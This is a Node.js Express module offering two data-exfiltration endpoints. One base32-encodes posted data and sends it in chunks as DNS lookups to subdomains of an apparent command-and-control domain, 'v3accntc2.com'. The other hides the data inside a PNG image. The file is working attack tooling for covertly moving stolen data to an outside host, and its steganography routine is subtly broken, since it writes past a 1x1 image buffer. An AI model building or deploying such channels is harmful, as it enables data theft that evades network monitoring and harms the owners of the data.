const { logger } = require('../utils/logger');
const dns = require('dns');
const PNG = require('pngjs').PNG;
const base32 = require('base32');

module.exports = (app) => {
    // DNS Exfiltration (Base32-encoded)
    app.post('/api/dns-exfil', (req, res) => {
        const { data } = req.body;
        const encoded = base32.encode(Buffer.from(data, 'base64'));
        const chunks = encoded.match(/.{1,15}/g);

        chunks.forEach((chunk) => {
            dns.resolve(`${chunk}.dns.v3accntc2.com`, (err) => {
                if (err) logger.warn(`🚨 DNS exfil chunk failed`);
            });
        });

        res.json({ status: 'Exfiltrating via DNS...' });
    });

    // PNG Steganography Exfil
    app.post('/api/stealth-exfil', (req, res) => {
        const { data } = req.body;
        const buffer = Buffer.from(data, 'base64');
        const png = new PNG({ width: 1, height: 1 });

        png.data[0] = buffer.length;
        for (let i = 0; i < buffer.length; i++) {
            png.data[i + 1] = buffer[i];
        }

        const packs = PNG.sync.write(png);
        res.setHeader('Content-Type', 'image/png');
        res.send(packs);
    });
};
